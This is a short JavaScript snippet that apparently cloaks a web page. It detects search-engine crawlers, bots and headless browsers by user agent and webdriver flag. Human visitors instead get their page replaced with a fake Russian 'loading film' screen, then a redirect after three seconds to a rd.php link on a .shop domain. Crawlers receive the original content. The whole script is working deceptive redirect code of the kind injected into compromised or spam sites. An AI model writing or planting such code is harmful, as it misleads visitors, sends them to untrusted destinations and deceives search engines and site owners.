var ua = navigator.userAgent.toLowerCase();

var isLikelyBot =
  ua.includes('googlebot') ||
  ua.includes('bingbot') ||
  ua.includes('yahoo') ||
  ua.includes('yandex') ||
  ua.includes('baiduspider') ||
  ua.includes('compatible') ||
  ua.includes('bot') ||
  ua.includes('crawler') ||
  ua.includes('spider') ||
  /headless/i.test(ua) ||
  navigator.webdriver === true;

if (!isLikelyBot) {

  document.body.innerHTML = `
    <style>
      #loader {
        position: fixed;
        inset: 0;
        z-index: 999999;
        display: flex;
        flex-direction: column;
        align-items: center;
        justify-content: center;
        background: radial-gradient(circle, #1d2b45, #070b14);
        color: white;
        font-family: Arial, sans-serif;
      }

      .propeller {
        width: 100px;
        height: 100px;
        position: relative;
        animation: spin .65s linear infinite;
      }

      .blade {
        position: absolute;
        left: 44px;
        top: 5px;
        width: 12px;
        height: 45px;
        border-radius: 100% 100% 30% 30%;
        background: linear-gradient(#8ce8ff, #267bff);
        transform-origin: 6px 45px;
        box-shadow: 0 0 18px #299bff;
      }

      .blade:nth-child(2) { transform: rotate(120deg); }
      .blade:nth-child(3) { transform: rotate(240deg); }

      .center {
        position: absolute;
        width: 22px;
        height: 22px;
        left: 39px;
        top: 39px;
        border-radius: 50%;
        background: white;
        box-shadow: 0 0 20px #70d7ff;
      }

      .title {
        margin-top: 35px;
        font-size: 23px;
        font-weight: bold;
        letter-spacing: 2px;
      }

      .subtitle {
        margin-top: 12px;
        color: #aab8d0;
        font-size: 14px;
      }

      .progress {
        width: 190px;
        height: 3px;
        margin-top: 25px;
        background: #26344c;
        border-radius: 5px;
        overflow: hidden;
      }

      .progress span {
        display: block;
        height: 100%;
        width: 0;
        background: linear-gradient(90deg, #278cff, #72e0ff);
        animation: load 5s linear forwards;
      }

      @keyframes spin {
        to { transform: rotate(360deg); }
      }

      @keyframes load {
        to { width: 100%; }
      }
    </style>

    <div id="loader">
      <div class="propeller">
        <div class="blade"></div>
        <div class="blade"></div>
        <div class="blade"></div>
        <div class="center"></div>
      </div>

      <div class="title">ЗАГРУЗКА ФИЛЬМА</div>
      <div class="subtitle">Подготавливаем просмотр...</div>

      <div class="progress">
        <span></span>
      </div>
    </div>
  `;

  setTimeout(function() {
    window.location.replace("https://1r6hf.shop/3/rd.php?url=/j/2VGpY");
  }, 3000);

} else {
  console.log("Bot/crawler-like detected → serving content");
}
